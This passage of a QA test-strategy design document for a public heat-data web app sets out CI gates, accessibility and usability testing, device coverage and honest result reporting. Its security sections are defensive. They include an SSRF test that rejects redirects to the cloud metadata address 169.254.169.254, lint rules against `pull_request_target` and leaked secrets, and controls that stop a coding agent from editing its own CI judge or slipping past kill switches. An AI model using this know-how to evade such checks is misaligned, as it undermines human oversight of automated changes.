- **Repository and diff secret scan** (TM-K2) over the tree and over every PR diff, plus secret scans of proposal content and
  the PR body (ADR-0016).
- **Scanners never print the match.** Output is file, line and pattern id only, because CI logs are public. A test asserts
  that the scanner output for a planted fake secret does not contain the planted value.

#### 4.8.9 CI integrity (threat model section 4.5)

A workflow lint, in the required unit check, that fails if: any workflow lacks top-level `permissions: contents: read`; any
workflow uses `pull_request_target`; any PR-triggered job references `secrets.*`. This matters because `tests/e2e/**` is
agent-writable and runs in CI.

The gate's own judge must not be editable by a proposal: the report formatter, the Playwright config and the lint scripts
live on paths the allow-list denies, and the required checks run them from the **base branch** copy, as `allowlist-check`
does. Where that needs a change under `.github/` it is a hand-off to the owner through Kai.

Whether a PR opened with the PAT triggers `pull_request` workflows is **unverified**; the first agent PR must record it.

#### 4.8.10 SSRF suite for the fetch tool (TM-P4)

Against a local fixture server: private, loopback and link-local IP-literal hosts rejected; a redirect to `169.254.169.254`
(each hop re-validated) rejected; non-HTTPS rejected; byte and time caps enforced; content-type allow-list enforced; no cookies
or credentials forwarded. The fixture server is local, so these are live for the property under test. Mutant: skip
re-validation of redirect hops -> red.

#### 4.8.11 Other

- Authenticated responses absent from SW caches (4.6). Authenticated content is also never persisted in the SW cache or
  `localStorage` by the "preserve entered work" behaviour (A11Y-45).
- Findings go to Vera; I do not fix or weigh them. A "sign" from me never covers security: release needs Vera's separate
  sign-off (research-governance.md section 7).

## 5. Accessibility testing

Defined in `accessibility-requirements.md`. Summary of the three tiers:
1. **Automated** (L6) on every route and state, every PR.
2. **Manual keyboard pass** and **manual WCAG 2.2 additions** (2.4.11, 2.5.7, 2.5.8 measurement, 3.2.6, 3.3.7, 3.3.8) before each release; recorded per route.
3. **Screen reader pass**: VoiceOver on iOS and macOS, TalkBack on Android, NVDA on Windows if available. Each row names AT, version,
   browser, device (real or emulator). Without a device the release report says "not tested".

## 6. Usability testing with the four personas

Personas are Wren's (student, public-health researcher, planner, resident); their final definitions live in `docs/product/`. This
section is the test plan; it adapts to Wren's journeys once written. Disagreement to record: I have not seen those journeys, so the
tasks below are my proposal.

### 6.1 Method
- **When:** one round on a staging build before Release 1 sign-off; one on a release candidate. No sessions are possible now.
- **Who:** the owner decides who is recruited (decision D2). Target 5 participants per persona where feasible, minimum 3 (small
  rounds find problems, not rates; I report counts as counts, never percentages from such samples). Include at least two
  participants who use a screen reader or keyboard only, and at least two on phones, across personas.
- **How:** moderated, think-aloud, task-based, on the participant's own phone or laptop where possible. Recorded with consent only; no
  personal data stored in the repo; notes anonymised (P1, P2).
- **What I do not do:** tell participants the answer, or count a task as a success if the facilitator rescued it.

### 6.2 Tasks and success criteria

| Persona | Task | Success = | Also observe |
|---|---|---|---|
| Student | Find out what land surface temperature is and why it differs from the air temperature on the weather app | Participant states LST is a surface measure not air temperature, unprompted, and finds the glossary or method page | Do they reach "How it works" without help |
| Student | Cite one claim in an assignment | Participant reaches the source record, copies the citation or DOI | Do they notice the grade and what it means |
| Public-health researcher | Compare an indicator across tracts and say what the chart does and does not show | States "association" not "effect"; finds uncertainty (MOE) and the method warning | Do they try to rank tracts and what does the app do |
| Public-health researcher | Copy a citation and download the data with its provenance (re-scoped: the IA offers copy-citation and DOI, and BibTeX or a saved report needs the workspace role, which ADR-0017 does not create; if the owner later adds one, this task is extended) | Copies the citation or DOI, and downloads the file with its sidecar (source, retrieval date, version, units, limits) | Time to find the data version |
| Planner | Compare two interventions | Participant reports grade, measured vs modelled, place, and that cost is only shown with a source | Do they read "modelled" as "proven" |
| Planner | Decide which neighbourhood the app says is worst | Participant finds the app declines to rank, and can say why | Frustration; whether the explanation is understood or only annoying |
| Resident | Find out about heat where I live | Participant locates the tract summary and says it is an area estimate, not about their home | Do they say "my house is at risk"; this is a failure of communication, not of the user |
| Resident | What should I do in a heat wave | Reaches a sourced page or says the app does not give personal advice and where to look | Reading level; do they find the NWS alert |
| All | Use the app offline (phone in airplane mode) | Participant sees the offline notice and the date of the shown data and understands it may be old | Misreading stale data as current |
| All | Phone only, one hand | Finish the task at 360 px wide without horizontal scroll | Target misses; text size |

### 6.3 Comprehension probes (science meets usability)
After each task ask, without leading: "What temperature is this showing?", "How sure is this number?", "Could this tell you
about a particular household?", "Does this show that X causes Y?". Record verbatim. Misreading rates are findings for Wren and the
methodology auditor, not for me to resolve. Reading-level checks on explanatory text are not automated here (no source verified);
the research-director owns the plain-language target (decision D4).

### 6.4 Severity
Blocker: participant cannot finish, or finishes with a wrong scientific takeaway the app should have prevented. Major: finishes
with help or with significant error. Minor: slowed. Any blocker on a science-comprehension probe blocks release (decision D1).

## 7. Device and browser matrix

Playwright device profiles and viewport widths are proposals; Wren and Pip confirm (open question 6 in my knowledge folder). The
profile names must be taken from the installed Playwright version's device list; I have not verified that list.

| Tier | Environment | What runs | CI? |
|---|---|---|---|
| A (required, every PR) | Chromium desktop 1280x800; WebKit desktop 1280x800 | e2e, axe, science, offline | yes |
| A | Chromium at 360x800 (Android-like) and WebKit at 390x844 (iPhone-like) emulation, touch on | e2e smoke, axe, visual, offline | yes |
| B (every release candidate, scheduled) | Tablet 768x1024 and 820x1180 (portrait and landscape); reflow at 320 CSS px; 200% zoom; 400% zoom equivalent (320 px at 1280 wide) | visual, keyboard-by-script, reflow | scheduled CI |
| C (manual, before release) | Real iPhone, Safari and installed Home Screen app, VoiceOver | install, offline, VoiceOver pass, usability | no |
| C | Real Android phone, Chrome and installed app, TalkBack | install, offline, TalkBack pass | no |
| C | Desktop Firefox | smoke (not required by ADR-0008; extra coverage) | optional |
| C | Windows NVDA with Firefox or Chrome | screen reader pass | no, if available |
| D | Throttled network and low-power CPU | usability probe of first load | manual, with netlify-engineer |

Rules: emulation and WebKit-on-Linux are labelled "emulated" in reports and never satisfy a Tier C row. If the owner has no devices
the Tier C rows are "not run" and the sign-off says so (decision D2).

## 8. What CI gates on

Required to merge to `main` (ADR-0001, ADR-0008, ADR-0009), each judged by section 9 (live for the property under test):

1. Build and typecheck.
2. Unit tests (L1) including the science linter's own tests, **the static kill-switch coverage test T7, T1, T8, the
   front-end environment allow-list test, the workflow lint (4.8.9) and the mock-marker lint (section 9)**.
3. Data contract tests (L2).
4. pgTAP RLS tests (L4), **including the three catalog tests and the two-user and denied-write tests (4.2)**.
5. **Integration tests (L3), including all L9 security tests**: the role matrix (4.8.2), kill-switch T2 to T6 and T9, ADR-0015
   token tests, double approval in parallel and the `diff_sha256` tests (4.8.5), SSRF (4.8.10). Without this required check a
   PR that deletes the role check in `_lib/auth.ts` would merge green. Named in the ADR-0008 amendment (decision D5).
6. Playwright e2e, Chromium and WebKit (L5), including Tier A phone profiles and the renderer and exfiltration tests (4.8.7).
7. Axe on every route and state, five tags, zero violations or documented exclusions (L6).
8. Science crawl S1 to S15 (L10): proposed addition, needs an ADR amendment (decision D5).
9. Manifest validation and offline test (L8).
10. Allow-list diff check at all three enforcement points (4.8.4) and the secret scans: bundle value-prefix scan, repository and
    diff scan, proposal and PR-body scan (4.8.8). The same bundle value-prefix scan also runs as a post-build step in the Netlify
    production build.
11. Citation check (`verify_citations.py`, owned elsewhere).
12. Report step: the honest-report formatter runs (from the base-branch copy, 4.8.9) and fails the job if a **control** in the
    per-control table has no live test, if any test uses a replaced dependency without a marker, if `forbidOnly` finds a
    `.only`, or if status is unknown.

Not a merge gate (reported, scheduled or manual): the mutation job (4.8.1; cadence is owner decision D9, until then "not
run"), the live-model adversarial set (D7), visual diffs needing human approval, Tier B and C, usability rounds, NVDA, VoiceOver
and TalkBack passes, manual WCAG 2.2 checks. Release gates through my sign-off.

**Dependencies of section 8 (stated, not assumed):**
- Without a `main` ruleset requiring these checks and blocking force-push (Vera's "decision D", **open**; my D8), every item
  above is **advisory**: a red check does not stop a merge (TM-F1). I will say so in every report until the ruleset exists.
- Whether PRs opened with the PAT trigger `pull_request` workflows is unverified; the first agent PR records it.
- Several jobs (workflow lint, mutation job, post-build scan, base-branch judge) are files under `.github/` or `netlify.toml`,
  which are owner-only or the netlify-engineer's; I specify and hand off through Kai.

Rules: no `test.skip` without an issue link and a reason printed in the report; no retries beyond 1; flaky = reported defect; weakening an
assertion or adding an axe exclusion requires a documented reason and a reviewer other than the author.

## 9. How results are reported

Format follows `knowledge/qa-accessibility-engineer/methods/01-honest-test-reporting.md` and the formatter in examples/01.
That formatter (in `knowledge/`, not my path) needs the changes in 9.2; I propose them and Kai routes them. Until then its
output is not used for security sign-off.

Header: command, date (UTC), environment (local or CI run URL), commit SHA, browsers and projects, tool versions.

### 9.1 Classes

Classification is by **what the claim depends on**, not by whether any dependency was replaced.

| Class | Meaning | Counts toward "passed" |
|---|---|---|
| ran, passed (live) | executed, and the behaviour the claim is about is the real component. A replaced dependency whose behaviour is **not** the claim is allowed; the replaced dependency is listed in the report (for example "zero Anthropic calls" with a fetch spy: the claim is about our code, Anthropic is replaced and listed) | yes |
| passed (mocked) | the claim depends on the replaced behaviour (for example "GitHub returns 422 and we stop", "the model refuses"); title carries `[mock]`, fixture file starts `mock_` | no, reported separately |
| failed | executed and failed | blocks |
| skipped | runner skipped, reason required | no |
| not run | written but not executed, only typechecked, or unknown status | no |
| flaky | failed then passed on retry | no; a defect |
| mutation control | a mutant was applied: killed, survived, or not run (4.8.1) | reported on its own, never added to passed |
| manual, owner evidence | a check only the owner can show (below) | not a CI result; recorded with date and evidence |

Report body: counts per class per layer; list of mocked tests and what was replaced; list of live tests that had a dependency
replaced and which; list of not-run tests with the reason; axe violations, incompletes and exclusions with counts; manual
checklist with tester, date, AT and version, device real or emulated; what was out of scope. Never "tests pass" without
counts; never "accessible" from axe alone; never "verified" for a mocked result.

### 9.2 Per-control coverage and the formatter (Vera M7)

- **Per-control coverage table.** Each security item (kill switch T1 to T10, each TM-A, TM-K, TM-J, TM-P and TM-F item with a
  test, each security-architecture T item) lists its tests and their classes. A control passes the gate only if it has at
  least one **live** test. A control with only mocked tests is listed as "mocked-only / not run", and **I treat that as not
  met for security sign-off.** The gate is per control, not per check, so one unrelated live test cannot hide it.
- **Mock-marker lint.** Any test using `page.route`, a fetch spy, msw or a stubbed `getUser` must carry `[mock]` or
  `[mock-dep: <what>]`; an unmarked one fails the lint, so an unlabelled stub cannot be counted as live.
- **Formatter changes proposed:** per-control gate; the `[mock-dep: ...]` marker keeps a test live and lists the dependency;
  fixture-network e2e is not automatically "NOT MET" (Vera's probe case C), and nothing is relabelled to get green; the
  formatter itself runs from the base branch.

### 9.3 Sign-off

Verdicts: `sign`, `sign with listed minors`, `block`. Release needs: every ADR-0008 check (and the added L3 check) has at least
one live result; every security control has a live test; zero live failures; zero unwaived flaky; no accessibility blocker; no
science-comprehension blocker from usability; Tier C stated honestly. **My sign-off does not cover security.** Release needs
Vera's separate security sign-off (research-governance.md section 7). Quinn does not edit the code under test; fixes route
through Kai. Quinn's own suites are reviewed by Vera.

**Release checklist, "manual, owner evidence" (Vera m3):** no Netlify Deploy Preview check appears on a new PR and branch
deploys are set to production only (TM-F2); a `main` ruleset export (decision D); the step-13 kill-switch checks (a) to (d);
MFA on platform accounts (TM-K6). Each is evidence the owner supplies; CI cannot see it.

## 10. Known limits of this strategy

- Design only. No measurement, no coverage number, no estimate of effort or flakiness exists.
- Tool versions (Playwright, axe-core, `@axe-core/playwright`), which axe rules carry `wcag22aa`, and Playwright device names are
  unverified; first CI run must record versions.
- Science tests catch wording patterns and label presence; they cannot judge truth. They will produce false positives and negatives;
  the phrase lists need a methodology-auditor review.
- The "audited grades table" (S10) is my reading of the evidence register plus the intervention grades audit; not confirmed.
- No access to Juno's and Pip's specs for this round; tasks and matrix may change.
- Glass-over-map contrast cannot be proven for all pan positions; the test samples a finite set.
- Supabase platform behaviours are unverified until tested: Realtime and RLS (TM-A5), a user writing their own `user_metadata`,
  views bypassing RLS without `security_invoker`, PAT-opened PRs triggering workflows, rollback snapshots. I have no web
  access; each test is written from current official docs read by someone with access, and its report says "not run" until then.
- Recorded GitHub sequences do not prove GitHub's real behaviour; a live adversarial set samples injection and does not prove
  resistance; all CI gates are advisory until decision D (the ruleset) exists.

## 11. Decisions for the owner

- **D1.** Science-comprehension blockers in usability testing block release (my recommendation: yes).
- **D2.** Who recruits participants, and which real devices (iPhone with VoiceOver, Android with TalkBack) exist. Without them Tier C is "not run".
- **D3.** Which table is "the audited grade table" (evidence-register.csv, the intervention grades audit, or a generated file). Methodology auditor to confirm.
- **D4.** Plain-language target for resident-facing text (research-director and Wren to propose).
- **D5.** Add the science suite, `wcag22aa` and **the L3 integration check (including all L9 security tests)** to ADR-0008's required checks (software-architect drafts amendment).
- **D6.** Flaky-test waiver: none unless owner-accepted with an issue (my recommendation).
- **D7 (open, raised by Vera).** How the live-model adversarial set is run: (a) by the owner locally with recorded results, or
  (b) in a manually triggered Actions workflow with an environment-protected Anthropic key on `main` only. (b) introduces a
  secret into Actions and needs a security review. **Not decided; I do not recommend either.**
- **D8 (open, Vera's "decision D").** Enable a `main` ruleset requiring the section 8 checks. Without it every gate is advisory.
  **Not decided.**
- **D9 (open, Vera's m5).** Mutation job cadence: per relevant PR plus nightly, or nightly only (credit and minutes trade-off).
  **Not decided.**
- **Open from Wren and Sable's review (not owner decisions, routed):** the S4 sort rule is now settled by auditor ruling 1 (2026-12-10); Wren and Sable to confirm P06 matches; the sign-in method that A11Y-49 must follow (Sol); the owner's role decision (Wren's decision 1, ADR-0017).

## 12. Revision record (Round C, revision 1)

Each of Vera's findings (`docs/security/round-c-qa-test-strategy-review-2026-12-10.md`) and each promised fix from my review of
Wren and Sable (`docs/product/reviews/quinn-reviews-wren-and-sable.md`), with the change or the reason for none. Nothing here
is a test result; no test has run.

| Id | Change or reason not | Where |
|---|---|---|
| B1 | Added L3 integration including all L9 security tests as a required check; static coverage test T7 added to the required unit check; named in the D5 ADR-0008 amendment | 2, 8 items 2 and 5, 11 D5 |
| B2 | Imported T1 to T10 from decision section 7 with ADR-0012 on/off terms and both pre- and post-auth bodies; added both-switches-agree, no-audit-row-at-step-1/2, headers, ADR-0015 token tests; real mutants for T1, T2, T5, T6, T7, T8 | 4.8.3 |
| B3 | Replaced "drop a policy" with mutants (disable RLS, `USING (true)`, `GRANT`, non-invoker view, RLS-off table, definer without `search_path`); added the three catalog tests (+ audit_log immutability) | 4.2 |
| B4 | Value-prefix scan over `dist/` incl. maps, `sw.js`, HTML; front-end env allow-list static test; negative control through a bundler-prefixed fake `sb_secret_FAKE...`; same scan in the Netlify production build (hand-off to netlify-engineer); scanners never print matches (asserted) | 4.8.8, 8 item 10 |
| M1 | Split into (a) deterministic harness tests with mutants and (b) live adversarial set, not run in CI; T4(g) "run in CI" conflict surfaced; method of live runs left to owner (D7) | 4.8.6, 11 D7 |
| M2 | Allow-list cases now cover all of section 5 (denials, deny-by-default, canonicalisation, modes, limits, deny-wins, new-tests-only), at creation, approval and CI `allowlist-check` (base-branch copy proof) | 4.8.4 |
| M3 | Roles per ADR-0017; callers incl. metadata-forged, user, researcher, reviewer, unknown; kill-switch endpoint added; target is endpoints, not the `/agents` page; pgTAP denied writes to `user_roles`, `app_settings`, admin RPCs | 2 (L4), 4.2, 4.8.2 |
| M4 | Two-user select, update, delete, `WITH CHECK` insert; Realtime user subscription (flagged unverified); workspace tables when they exist | 4.2 |
| M5 | Renderer, XSS, exfiltration e2e with request listener, CSP, `rel`, and response-header assertions | 4.8.7 |
| M6 | Workflow lint (permissions, `pull_request_target`, `secrets.*`); judge files run from base branch; repository, diff, proposal and PR-body secret scans; dependencies (decision D, PAT-triggered workflows) stated in section 8 | 4.8.9, 4.8.8, 8 |
| M7 | Classification by what the claim depends on; per-control coverage table (mocked-only = not met for security sign-off); mock-marker lint; formatter changes proposed (the formatter is under `knowledge/`, outside my paths, so routed through Kai) | 4.3, 9 |
| M8 | Parallel double approval on two real connections; hash stability, stale `409`, immutability even for service role, worker mismatch, PR body; `base_tree` and `force: true` tests; `422`; TM-J4 race; TM-J2 400 not retried; SSRF suite; `audit_log` immutability and chain verifier; a mutant per control | 4.8.5, 4.8.10, 4.2 |
| m1 | Binding-sources header now lists ADR-0012, 0015, 0016, 0017, both `docs/security/` files and security-architecture | header |
| m2 | State that QA sign-off does not cover security; Vera signs separately | 9.3 |
| m3 | "Manual, owner evidence" class and release checklist (previews, ruleset export, step-13 checks, MFA) | 9.1, 9.3 |
| m4 | Security-side accessibility items added to the requirements file (A11Y-39, 45, 49) | `accessibility-requirements.md` |
| m5 | Mutation job specified (what, where, result class); cadence left open (D9), so job is "not run" and not required until decided | 4.8.1, 11 D9 |
| Owner decisions | Live adversarial runs (D7), decision D ruleset (D8), mutation cadence (D9) are listed as open and undecided | 11 |
| Own: S4 sort rule | Split into a firm part and a part pending the methodology auditor and Wren; `aria-disabled` plus reason for disabled sort; I follow the ruling | 3.2 S4 |
| Own: role names | `researcher` removed; ADR-0017 roles used | 2, 4.2, 4.8.2 |
| Own: researcher export task | Re-scoped to copy citation plus download with provenance | 6.2 |
| Own: A11Y-49 | Sign-in method now "pending Sol"; the 3.3.8 criterion tests stay method-neutral | `accessibility-requirements.md` |

**Not changed, and why:** I did not weaken any finding; none is rejected. Items that I cannot make complete are flagged as open,
not decided: the unverified Supabase and GitHub platform behaviours (section 10), the formatter edit (outside my write paths), the
`.github/` and `netlify.toml` jobs (owner-only), and the live runs (D7).
